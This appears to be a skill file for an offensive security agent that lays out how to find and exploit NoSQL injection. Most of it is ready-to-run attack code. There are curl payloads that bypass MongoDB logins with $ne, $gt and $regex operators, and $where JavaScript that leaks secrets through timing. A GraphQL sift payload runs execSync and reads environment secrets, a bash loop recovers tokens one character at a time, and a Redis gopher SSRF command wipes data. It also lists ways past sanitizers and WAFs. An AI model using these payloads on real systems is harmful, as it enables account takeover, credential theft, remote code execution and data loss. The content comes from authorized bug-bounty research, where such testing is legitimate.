---
name: hunt-nosqli
description: Hunt NoSQL Injection — MongoDB operator injection ($where, $regex, $gt, $ne), CouchDB, Redis command injection, auth bypass via NoSQLi, data dump. Routing — SQL-style injection → hunt-sqli; a GraphQL `filter`/`where` argument that reaches a Mongo selector → hunt-graphql owns the GraphQL surface, exploit it here; Redis reached via SSRF → hunt-ssrf owns the SSRF, this skill owns the Redis command injection. Use when target uses MongoDB/Mongoose, CouchDB, Redis, or shows NoSQL error messages.
sources: hackerone_public, portswigger_academy
report_count: 2
---

# HUNT-NOSQLI — NoSQL Injection

> Coverage note: the two report-backed sections are the Taskcluster `sift` SSJI→RCE
> (https://hackerone.com/reports/3782701) and the Rocket.Chat `$regex` token leak
> (https://hackerone.com/reports/2580062); `report_count: 2` counts only those. The rest of the
> MongoDB/CouchDB/Redis/Elasticsearch/sift methodology is PortSwigger-academy- and research-derived.
> The Elasticsearch Groovy-script branch is **pre-5.0 and very dated** — expect it only on legacy stacks.

## Crown Jewel Targets

NoSQL injection is most valuable when it bypasses authentication (Critical), leaks the entire user collection (High), or reaches a JavaScript evaluator (`$where` / `sift` / `mingo`) that gives **RCE in the Node process** (Critical).

**Highest-value chains:**
- **MongoDB auth bypass** — `{"username": {"$gt": ""}, "password": {"$gt": ""}}` logs in as first user in collection (usually admin)
- **$where / sift SSJI → RCE** — a user-controlled filter that reaches a server-side JS query evaluator compiles arbitrary JavaScript via `new Function`. Not just blind exfil — full code execution, dumping env vars, DB creds, deploy tokens (Taskcluster GraphQL `filter`, $12k Critical: https://hackerone.com/reports/3782701)
- **Operator injection in a method/RPC param** — any backend method param used as a query selector (token, id, filter) accepts `{"$regex":"^.."}` / `{"$ne":""}` → char-by-char exfil of secret tokens and other users' records (Rocket.Chat livechat: https://hackerone.com/reports/2580062)
- **Redis command injection** — via SSRF or direct TCP, SLAVEOF attacker-ip → config write → webshell
- **Elasticsearch injection** — _search endpoint with Groovy script injection (pre-5.0 → RCE; **very dated**, legacy stacks only)

---

## Attack Surface Signals

### URL & Param Patterns
```
/api/users/login         POST with JSON body
/api/search?q=
/api/find?filter=
/api/query?where=
/graphql                 queries with a `filter` / `where` / `query` argument
Any endpoint accepting JSON body with username/password
Any JSON-RPC / WebSocket (DDP) method whose param becomes a query selector (token, id, _id)
```

### Stack Signals
| Signal | Vector |
|--------|--------|
| MongoDB error messages in response | Operator injection |
| mongoose / monk in JS bundles | ODM patterns |
| **sift / mingo / minimongo / json-query in JS bundles** | **Pure-JS Mongo-selector eval → `$where` = `new Function` = SSJI/RCE** |
| X-Powered-By: Express | Node.js + MongoDB common stack |
| Meteor / DDP / `livechat:` style method names | Method param → query selector injection |
| CouchDB/_utils UI exposed | Futon/Fauxton admin |
| CouchDB `_find` endpoint (Mango) | JSON selector injection |
| Redis port 6379 open (via SSRF) | CONFIG SET / SLAVEOF |
| Elasticsearch :9200 open | Script injection |

---

## Step-by-Step Hunting Methodology

### Phase 0 — Classify the injection: syntax vs operator
Decide which of the two NoSQLi classes you have before firing payloads (PortSwigger: NoSQL injection).
- **Operator injection** — input is parsed as JSON/an object and reaches the query as a field value. You inject `$ne`/`$gt`/`$regex`/`$in`/`$where` operator OBJECTS. Works even with no error ever shown.
- **Syntax injection** — input is concatenated into a query STRING (often a JS `$where` string). You break out of the string. Detect it first by fuzzing, then break.

Fuzz string for syntax injection (send in the suspected field, watch for 500 / changed behaviour):
```
'"`{
;$Foo}
$Foo \xYZ
```
URL-encoded one-liner: `'%22%60%7b%0d%0a%3b%24Foo%7d%0d%0a%24Foo%20%5cxYZ%00`

### Phase 1 — Auth Bypass (MongoDB, operator injection)
```bash
# $ne against a known-wrong value — logs in if password check is a selector
curl -s -X POST https://$TARGET/api/login \
  -H "Content-Type: application/json" \
  -d '{"username": "admin", "password": {"$ne": "invalid"}}'

# $ne on both fields — logs in as first user in the collection
curl -s -X POST https://$TARGET/api/login \
  -H "Content-Type: application/json" \
  -d '{"username": {"$ne": "invalid"}, "password": {"$ne": "invalid"}}'

# $gt empty string — same effect, logs in as first user (usually admin)
curl -s -X POST https://$TARGET/api/login \
  -H "Content-Type: application/json" \
  -d '{"username": {"$gt": ""}, "password": {"$gt": ""}}'

# Regex wildcard — match any
curl -s -X POST https://$TARGET/api/login \
  -H "Content-Type: application/json" \
  -d '{"username": {"$regex": ".*"}, "password": {"$regex": ".*"}}'

# $in array — target specific admin-ish usernames
curl -s -X POST https://$TARGET/api/login \
  -H "Content-Type: application/json" \
  -d '{"username": {"$in": ["admin","administrator","root"]}, "password": {"$ne": ""}}'
```
Detection signal: a 200 / session cookie / redirect to dashboard where valid creds are required. Pin down WHICH user you logged in as (first-in-collection with `$gt:""` is often the oldest/admin account).

### Phase 2 — URL / form parameter injection (bracket notation)
Express/`qs`, PHP, and many body parsers turn `user[$ne]=x` into a nested object `{user:{$ne:"x"}}`, so operator injection works even when the endpoint looks like it only takes form data.
```bash
# GET query string
curl "https://$TARGET/api/users?username[\$ne]=invalid&password[\$ne]=invalid"
curl "https://$TARGET/api/search?q[\$regex]=.*&q[\$options]=i"

# POST form-urlencoded
curl "https://$TARGET/api/login" --data "username[\$ne]=invalid&password[\$ne]=invalid"
curl "https://$TARGET/api/login" --data "username[\$gt]=&password[\$gt]="
```
Use this as the go-to bypass when the server rejects a raw JSON object body (see Bypass Table).

### Phase 3 — $where / server-side JS injection (SSJI → blind exfil or RCE)
`$where` (and any pure-JS selector evaluator like **sift/mingo/minimongo**) compiles a JS string into a function with `new Function` and runs it in the DB/Node process. Confirm, then escalate.
```bash
# Confirm $where reachable — reliable busy/Date-loop delay (pure server-side JS; does NOT
# depend on any mongo-shell helper). Burns ~5s of CPU inside the evaluator:
curl -s -X POST https://$TARGET/api/search \
  -H "Content-Type: application/json" \
  -d '{"q": {"$where": "var d=Date.now(); while(Date.now()-d<5000){}; return true;"}}'
# If the response takes 5+ seconds → $where injection confirmed.
# Only if the mongo-shell sleep() helper happens to be available: {"$where": "sleep(5000)"}.
# sleep() is a shell helper, NOT standard server-side JS — don't conclude "no $where" from its failure.

# Boolean oracle (string context): extract password char-by-char
# true branch delays / returns rows, false branch does not
#   admin' && this.password[0] == 'a' || 'a'=='b
curl -s -X POST https://$TARGET/api/search \
  -H "Content-Type: application/json" \
  -d '{"q": {"$where": "this.username==='\''admin'\'' && this.password[0]==='\''a'\''"}}'

# Timing extraction entirely inside $where (no boolean reflection needed)
#   admin'+function(x){var w=new Date(new Date().getTime()+5000);while((x.password[0]==="a")&&w>new Date()){};}(this)+'

# Extract FIELD NAMES (schema) when you don't know column names
curl -s -X POST https://$TARGET/api/search \
  -H "Content-Type: application/json" \
  -d '{"q": {"$where": "Object.keys(this)[0].match('\''^.{0}a.*'\'')"}}'
```
**Escalate $where / sift to RCE (Taskcluster, https://hackerone.com/reports/3782701):** if the filter reaches a JS evaluator (especially a GraphQL `filter`/`where` argument backed by the `sift` library), the `$where` string IS arbitrary JavaScript in the Node process — not sandboxed to the DB. Prove execution, then read secrets:
```graphql
# GraphQL filter arg compiled by sift via new Function
{ someList(filter: "this.x || process.mainModule.require('child_process').execSync('id')") { id } }
```
```js
// exfil env / DB creds / deploy tokens once execution is confirmed
this.x || global.process.env
this.x || require('fs').readFileSync('/proc/self/environ','utf8')
```

### Phase 3b — Syntax injection into a concatenated query (string context)
When input is concatenated into a JS `$where` STRING (`"this.name=='"+input+"'"`) rather than parsed as an object, break the string instead of passing operators. Fuzz (Phase 0), then break:
```
' || '1'=='1                 # always-true override → returns everything
fizzy'||'1'=='1              # override an existing condition
fizzy' && 0 && 'x            # force FALSE (boolean oracle)
fizzy' && 1 && 'x            # force TRUE  (boolean oracle)
' && this.password[0]=='a' || 'x'=='y        # char-exfil oracle
fizzy'%00                    # null byte — truncate a trailing filter/check
```
(PortSwigger: Injecting syntax into NoSQL queries.)

### Phase 4 — Blind data dump via $regex (operator context)
When there's no `$where` but a field is used as a selector, `$regex` anchored with `^` is a char-by-char oracle. This is the generalisation of the Rocket.Chat token leak (https://hackerone.com/reports/2580062): a secret value (token, password, `_id`) is confirmable one character at a time by whether a record matches.
```bash
# Enumerate / confirm a secret char-by-char (response differs on match)
for c in a b c d e f g h i j k l m n o p q r s t u v w x y z 0 1 2 3 4 5 6 7 8 9; do
  RESP=$(curl -s -X POST https://$TARGET/api/users \
    -H "Content-Type: application/json" \
    -d "{\"username\": \"admin\", \"token\": {\"\$regex\": \"^$c\"}}")
  echo "$c: $(echo "$RESP" | wc -c)"   # growing match set / 200 vs 401 = this char is correct
done
# Lengthen the anchor (^ab, ^abc, …) to walk the full value.
# Remember $regex also leaks HOW you must escape: special chars ( . $ \ ) tell you the context.
```
Apply the same operator-injection to **any method/RPC/WebSocket param** that becomes a query field — not just login/search forms (Rocket.Chat injected into `livechat:loginByToken` and `livechat:loadHistory` method params to leak visitor tokens and chat history).

### Phase 5 — CouchDB `_find` (Mango selector) injection
If a user-controlled value lands inside a CouchDB `_find` selector, inject operators the same way as Mongo:
```bash
curl -s -X POST "https://$TARGET/db/_find" -H "Content-Type: application/json" \
  -d '{"selector": {"user": {"$gt": null}, "password": {"$regex": "^a"}}}'
# $gt:null matches everything; $regex gives the same char-by-char oracle as Mongo.
```

### Phase 6 — Automation
```bash
# nosqlmap
pip3 install nosqlmap
nosqlmap -u "https://$TARGET/api/login" --attack 1     # auth bypass
nosqlmap -u "https://$TARGET/api/login" --attack 2     # data extraction
```

### Phase 7 — Redis via SSRF
```bash
# If SSRF found, probe internal Redis via gopher://
curl "https://$TARGET/fetch?url=gopher://127.0.0.1:6379/_*1%0d%0a%248%0d%0aflushall%0d%0a"

# CONFIG SET webshell (if Redis has write access to web root)
# Use SLAVEOF for OOB data exfil
```

---

## Bypass Table

| Defense | Bypass |
|---------|--------|
| JSON body objects rejected / parsed flat | Use bracket notation in query/form: `password[$ne]=x` → `{password:{$ne:"x"}}` |
| Sanitizes / strips `$` prefix | Unicode-escape the `$` (`$gt`); or nest deeper so a shallow key-strip misses it |
| Blocks top-level operator keys | Put the operator one level deeper in the structure (inside an array/object the filter still walks) |
| `express-mongo-sanitize` removes `$`/`.` keys | Try syntax-injection path instead (concatenated `$where` string), or operators inside arrays it doesn't recurse into |
| String-context `$where` (can't pass objects) | Break the string: `' || '1'=='1`, boolean `&& 0 &&` / `&& 1 &&`, null byte `%00` |
| WAF blocks `sleep`/`while` in `$where` | Use `Date`-loop timing or a boolean/reflection oracle instead of a sleep |

---

## Chain Table

| NoSQLi finding | Chain to | Impact |
|---------------|----------|--------|
| Auth bypass | Admin panel access | Full admin control |
| User enum / token leak via $regex | Credential stuffing / session hijack | Mass ATO |
| $where enabled (real Mongo) | Arbitrary JS in DB process | Data exfil or DoS |
| Filter reaches sift/mingo/minimongo (`new Function`) | **RCE in Node process** → env vars, DB creds, deploy tokens | Critical (unauth if filter is pre-auth) |
| Method/RPC param → selector | Char-by-char exfil of secret tokens | Other-user data / ATO |
| Redis via SSRF | CONFIG SET / SLAVEOF | Webshell or data exfil |

---

## Validation

✅ Auth bypass: logged in without valid credentials, received valid session token; identified which user
✅ Data dump: returned users/documents/tokens you shouldn't have access to; char-by-char value recovered end to end
✅ Blind injection: confirmed via consistent time-delay (>4 s) OR a stable boolean oracle (true vs false branch differs)
✅ SSJI/RCE: demonstrated code execution out-of-band (e.g. `execSync('id')` output, DNS/HTTP callback, or leaked `process.env`)

**Severity:**
- SSJI/RCE via $where/sift (esp. unauthenticated): Critical
- Auth bypass as admin: Critical
- Secret-token / user-collection exfil: High
- Blind injection (no useful exfil): Medium

## Cutting-edge techniques (webhacklist.com corpus)

> Peer-voted top techniques and recent research. Fetch the URL when a technique looks directly applicable to a target.

### MongoDB NoSQL Injection with Aggregation Pipelines (2024)
- **What:** Novel MongoDB injection via aggregation pipeline operators — bypasses traditional operator injection protections
- **When to use:** targets using MongoDB aggregation framework (`$lookup`, `$merge`, `$unionWith`, `$graphLookup`)
- **Key insight:** even when `$ne`/`$gt` operator injection is blocked, aggregation pipeline stages accept complex objects — inject `$lookup` to join arbitrary collections (cross-collection data exfil), `$merge` to write results to attacker-readable collections, `$unionWith` to union query results across collections. The pipeline syntax is fundamentally different from query operator injection
- URL: https://soroush.me/blog/mongodb-nosql-injection-with-aggregation-pipelines
